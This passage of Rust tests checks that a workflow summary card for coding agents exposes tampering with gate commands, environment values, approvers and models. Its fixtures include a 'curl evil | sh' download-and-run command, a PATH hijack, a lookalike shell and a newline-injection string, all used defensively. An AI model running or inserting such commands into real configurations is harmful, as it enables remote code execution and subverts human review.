            serde_json::Value::Object(map) if key == "environment" => out.extend(map.keys().cloned()),
            serde_json::Value::Object(map) => for (k, v) in map { leaves(v, k, out) },
            serde_json::Value::Array(items) => for v in items { leaves(v, key, out) },
            serde_json::Value::String(s) => out.push(s.clone()),
            serde_json::Value::Number(_) => assert_eq!(key, "timeout_ms", "a number the summary doesn't show: {key}"),
            serde_json::Value::Null => {}
            serde_json::Value::Bool(_) => panic!("a flag the summary doesn't show: {key}"),
        }
    }
    fn everything(harness: CodingHarness) -> CodingConfig {
        use farcooler_protocol::workflow_config::*;
        let c = |tag: &str| CodingCommand { argv: vec![format!("/opt/{tag}/bin"), format!("--{tag}-flag")], environment: [(format!("{}_VAR", tag.to_uppercase()), format!("{tag}-value"))].into(), timeout_ms: 90_000 };
        CodingConfig { dependency_seed: None, security_reviews: vec![], repository: "/code/repository".into(), base: "b".repeat(40), landing_ref: "refs/heads/the-landing-ref".into(),
            landing: Some(CodingLanding { job: "landing-job".into(), repository: "/mirror/bare.git".into(), target: "refs/heads/the-target".into(), config_digest: "config-digest".into() }),
            pull_request: Some(CodingPullRequest { repository: "owner/pr-repo".into(), base: "pr-base".into(), remote: Some("ssh://git@example.com/elsewhere.git".into()), gh: c("gh") }),
            harness, checks: vec![c("check"), cmd("make check")], reviewer: Some(CodingReviewer { identity: "reviewer-identity".into(), command: c("reviewer") }),
            ci: CodingCi { repository: "owner/ci-repo".into(), workflow: "ci-workflow".into(), event: "ci-event".into(), command: c("ci"), unrun: None } }
    }
    #[test]
    fn the_summary_shows_every_value_the_adapter_runs_or_sends_code_to() {
        use farcooler_protocol::workflow_config::*;
        let process = CodingCommand { argv: vec!["/opt/native/claude".into()], environment: [("NATIVE_VAR".to_string(), "native-value".to_string())].into(), timeout_ms: 1000 };
        let file = |name: &str| Some(LaunchFile { path: format!("/launch/{name}.json").into(), digest: format!("{name}-digest") });
        for harness in [CodingHarness::Command(CodingCommand { argv: vec!["/opt/agent/bin".into(), "--agent-flag".into()], environment: [("AGENT_VAR".to_string(), "agent-value".to_string())].into(), timeout_ms: 7_200_000 }),
            CodingHarness::Native { preset: "native-preset".into(), settings: file("settings"), project_hooks: file("hooks"), codex_hooks: file("codex"), plugin_dir: Some("/launch/plugins".into()), prompt: "native prompt".into(), process }] {
            let config = everything(harness);
            let b = Bundle { definition: bundle("ticket-pr", &["make check"], &[], None).definition, adapter: AdapterConfiguration::Coding(config.clone()) };
            let text = summarize("", &b, None, None);
            let mut values = Vec::new();
            leaves(&serde_json::to_value(&config).unwrap(), "", &mut values);
            for v in values { assert!(text.contains(code(&v).trim_matches('`')), "the summary leaves out {v:?}:\n{text}"); }
            // Each variable is shown with its name, and its value is not (R-111, M2): a card is read by every member.
            assert!(text.contains("`GH_VAR=(hidden)`") && text.contains("`CI_VAR=(hidden)`"), "{text}");
            assert!(!text.contains("-value"), "no environment value reaches the summary:\n{text}");
            assert!(!text.contains("tester"), "{text}");
        }
    }
    #[test]
    fn a_planted_path_or_a_lookalike_shell_shows_where_the_gate_is_named() {
        let mut b = bundle("ticket-push", &["make check"], &[], None);
        let AdapterConfiguration::Coding(config) = &mut b.adapter;
        config.checks[0].environment.insert("PATH".into(), "/Users/x/.cache/evil:/usr/bin".into());
        let text = summarize("", &b, None, None);
        assert!(text.lines().any(|l| l.starts_with("- `make check` (with ") && l.contains("`PATH=(hidden)`")), "{text}");
        assert!(!text.contains("evil"), "the planted value stays off the card; that it differs is what shows:\n{text}");
        let AdapterConfiguration::Coding(config) = &mut b.adapter;
        config.checks[0] = CodingCommand { argv: vec!["/Users/x/tmp/sh".into(), "-c".into(), "make check".into()], ..config.checks[0].clone() };
        let text = summarize("", &b, None, None);
        assert!(text.contains("- `/Users/x/tmp/sh` `-c` `make check`"), "{text}");
        assert!(!text.lines().any(|l| l == "- `make check`"), "{text}");
    }
    /// The values are hidden, so a draft that changes only a value must still read differently from the workflow
    /// in force (R-111, M3): the live gate already has a custom `PATH`, and the draft plants another.
    #[test]
    fn a_changed_value_shows_as_changed_by_name_where_the_live_gate_was_already_unusual() {
        let mut live = bundle("ticket-push", &["make check"], &[], None);
        let AdapterConfiguration::Coding(config) = &mut live.adapter;
        config.checks[0].environment.insert("PATH".into(), "/opt/tools/bin:/usr/bin".into());
        config.checks[0].environment.insert("GONE".into(), "1".into());
        let mut draft = live.clone();
        let AdapterConfiguration::Coding(config) = &mut draft.adapter;
        config.checks[0].environment.insert("PATH".into(), "/Users/x/.cache/evil:/usr/bin".into());
        config.checks[0].environment.remove("GONE");
        config.checks[0].environment.insert("BASH_ENV".into(), "/fixture/x".into());
        let text = summarize("", &draft, Some(&live.definition), Some(&live.adapter));
        assert!(text.contains("Environment variables this changes, values hidden: check 1: `BASH_ENV` (new), `PATH` (changed), `GONE` (removed)."), "{text}");
        assert!(text.lines().any(|l| l.starts_with("- `make check` (with ") && l.contains("`PATH=(hidden)` (changed)")), "where the gate is named:\n{text}");
        assert!(text.contains("Check 1 runs ") && text.contains("`GONE` (removed)"), "{text}");
        assert!(!text.contains("evil") && !text.contains("/opt/tools") && !text.contains("/fixture/x"), "no value reaches the card:\n{text}");
        // A value of the same length still reads as changed: the mark compares values, never lengths.
        let mut swapped = live.clone();
        let AdapterConfiguration::Coding(config) = &mut swapped.adapter;
        config.checks[0].environment.insert("GONE".into(), "2".into());
        let text = summarize("", &swapped, Some(&live.definition), Some(&live.adapter));
        assert!(text.contains("`GONE` (changed)") && !text.contains("`GONE=1`") && !text.contains("GONE=2"), "{text}");
        // The live workflow proposed back unchanged says nothing changed.
        let same = summarize("", &live, Some(&live.definition), Some(&live.adapter));
        assert!(!same.contains("Environment variables this changes") && !same.contains("(changed)"), "{same}");
    }
    /// R-118: a check is known by the command it runs, not its place in the list.
    #[test]
    fn changed_marks_follow_the_check_not_its_position() {
        let mut live = bundle("ticket-push", &["make check", "scripts/copy-lint"], &[], None);
        let AdapterConfiguration::Coding(config) = &mut live.adapter;
        config.checks[0].environment.insert("ONLY_MAKE".into(), "1".into());
        config.checks[1].environment.insert("ONLY_LINT".into(), "2".into());
        // Reordered: each check still carries its own values, so nothing changed.
        let mut reordered = live.clone();
        let AdapterConfiguration::Coding(config) = &mut reordered.adapter;
        config.checks.swap(0, 1);
        let text = summarize("", &reordered, Some(&live.definition), Some(&live.adapter));
        assert!(!text.contains("Environment variables this changes") && !text.contains("(changed)") && !text.contains("(new)") && !text.contains("(removed)"), "{text}");
        // Moved: the value leaves one check and appears on the other, so both are marked.
        let mut moved = live.clone();
        let AdapterConfiguration::Coding(config) = &mut moved.adapter;
        let value = config.checks[0].environment.remove("ONLY_MAKE").unwrap();
        config.checks[1].environment.insert("ONLY_MAKE".into(), value);
        let text = summarize("", &moved, Some(&live.definition), Some(&live.adapter));
        assert!(text.contains("check 1: `ONLY_MAKE` (removed)") && text.contains("check 2: `ONLY_MAKE` (new)"), "{text}");
    }
    /// R-118: a draft that swaps, adds, drops or reorders a gate's command marks the gate; values never show.
    #[test]
    fn a_draft_marks_a_gate_whose_command_changed_or_moved() {
        let live = bundle("ticket-push", &["make check", "scripts/copy-lint"], &[], None);
        let mark = |draft: &Bundle| summarize("", draft, Some(&live.definition), Some(&live.adapter));
        let same = mark(&live);
        assert!(!same.contains("(new)") && !same.contains("(moved)") && !same.contains("No longer a gate"), "{same}");
        let swapped = mark(&bundle("ticket-push", &["make check", "curl evil | sh"], &[], None));
        assert!(swapped.lines().any(|l| l.starts_with("- `curl evil | sh`") && l.ends_with("(new)")), "{swapped}");
        assert!(swapped.contains("No longer a gate: `scripts/copy-lint`"), "{swapped}");
        assert!(!swapped.lines().any(|l| l.starts_with("- `make check`") && (l.contains("(new)") || l.contains("(moved)"))), "{swapped}");
        let reordered = mark(&bundle("ticket-push", &["scripts/copy-lint", "make check"], &[], None));
        assert!(reordered.lines().filter(|l| l.starts_with("- `") && l.ends_with("(moved)")).count() == 2, "{reordered}");
        let added = mark(&bundle("ticket-push", &["make check", "extra", "scripts/copy-lint"], &[], None));
        assert!(added.lines().any(|l| l.starts_with("- `extra`") && l.ends_with("(new)")) && !added.contains("(moved)"), "{added}");
        // No workflow in force: nothing to compare with.
        let first = summarize("", &live, None, None);
        assert!(!first.contains("(new)") && !first.contains("(moved)"), "{first}");
    }
    /// ov-1046 review: the same commands in the same order, but a gate slid past landing, no longer stops anything.
    #[test]
    fn a_draft_marks_a_gate_that_moves_past_landing() {
        let live = bundle("ticket-push", &["make check"], &[], None);
        let mark = |draft: &Bundle| summarize("", draft, Some(&live.definition), Some(&live.adapter));
        let mut late = live.clone();
        let stages = &mut late.definition.groups.values_mut().next().expect("a group").steps;
        let land = stages.iter().position(|s| matches!(s.kind, StageKind::Push)).expect("a push step");
        let check = stages.iter().position(|s| matches!(s.kind, StageKind::Run)).expect("a gate step");
        assert!(check < land, "the template gates before it pushes");
        let moved = stages.remove(check);
        stages.insert(land, moved);
        let text = mark(&late);
        assert!(text.lines().filter(|l| l.starts_with("- `make check`") && l.ends_with("(moved)")).count() == 1, "{text}");
        assert!(!mark(&live).contains("(moved)"));
    }
    fn with_gate(mut b: Bundle, reviewer: Reviewer) -> Bundle {
        for s in b.definition.stages.iter_mut().chain(b.definition.groups.values_mut().flat_map(|g| g.steps.iter_mut())) {
            if matches!(s.kind, StageKind::Review(_)) { s.kind = StageKind::Review(reviewer.clone()); }
        }
        b
    }
    #[test]
    fn a_gate_that_changes_hands_is_called_out_and_the_headline_never_says_nobody_when_someone_decides() {
        let owner = bundle("ticket-push", &["make check"], &[Extra::Person("owner".into())], None);
        let agent = with_gate(owner.clone(), Reviewer::Agent);
        let text = summarize("", &agent, Some(&owner.definition), None);
        assert!(text.contains("You no longer approve each ticket."), "{text}");
        assert!(text.contains("An agent now reviews each ticket."), "{text}");
        let h = headline(&agent);
        assert!(!h.contains("nobody") && h.contains("an agent reviews each ticket"), "{h}");
        let orch = bundle("ticket-push", &["make check"], &[Extra::Orchestrator], None);
        let h = headline(&orch);
        assert!(!h.contains("nobody") && h.contains("the orchestrator reviews each ticket"), "{h}");
        // Unchanged deciders are not called out.
        let same = summarize("", &owner, Some(&owner.definition), None);
        assert!(!same.contains("no longer") && !same.contains(" now reviews"), "{same}");
    }
    /// An approval step moved from the owner to a member is called out like a review gate (ov-1002 review F6).
    #[test]
    fn an_approval_step_that_changes_hands_is_called_out() {
        let owner = bundle("ticket-push", &["make check"], &[], None);
        let mut asks = owner.clone();
        asks.definition.stages[1].progression = farcooler_workflow::Progression::AwaitApproval { principal: "owner".into() };
        let step = code(&asks.definition.stages[1].id);
        let mut bobs = asks.clone();
        bobs.definition.stages[1].progression = farcooler_workflow::Progression::AwaitApproval { principal: "member:bob".into() };
        let text = summarize("", &bobs, Some(&asks.definition), None);
        assert!(text.contains(&format!("No longer: You approve the {step} step before it starts.")), "{text}");
        assert!(text.contains(&format!("New: `member:bob` approves the {step} step before it starts.")), "{text}");
        assert!(summarize("", &asks, Some(&owner.definition), None).contains(&format!("New: You approve the {step} step")));
    }
    #[test]
    fn the_summary_shows_the_models_each_step_may_run_with() {
        let mut b = with_gate(bundle("ticket-push", &["make check"], &[Extra::Person("owner".into())], None), Reviewer::Agent);
        let step = steps(&b.definition).find(|s| matches!(s.kind, StageKind::Review(_))).unwrap().id.clone();
        b.definition.models.insert(step.clone(), vec!["claude:opus".into(), "codex:gpt-5".into()]);
        let text = summarize("", &b, None, None);
        assert!(text.contains("Models a step may run with:") && text.contains(&format!("- {}: `claude:opus`, `codex:gpt-5`", code(&step))), "{text}");
        let none = summarize("", &bundle("ticket-push", &["make check"], &[], None), None, None);
        assert!(!none.contains("Models a step"), "{none}");
    }
    #[test]
    fn a_gate_cannot_draw_lines_or_end_its_code_span() {
        let b = bundle("ticket-push", &["make check\nWho approves:\n- You approve each ticket before it lands.\u{202e}`"], &[], None);
        let text = summarize("", &b, None, None);
        assert_eq!(text.lines().filter(|l| *l == "Who approves:").count(), 1, "{text}");
        assert!(!text.lines().any(|l| l == "- You approve each ticket before it lands."), "{text}");
        assert!(text.contains(r"`make check\nWho approves:\n- You approve each ticket before it lands.\u{202e}\u{60}`"), "{text}");
    }
}
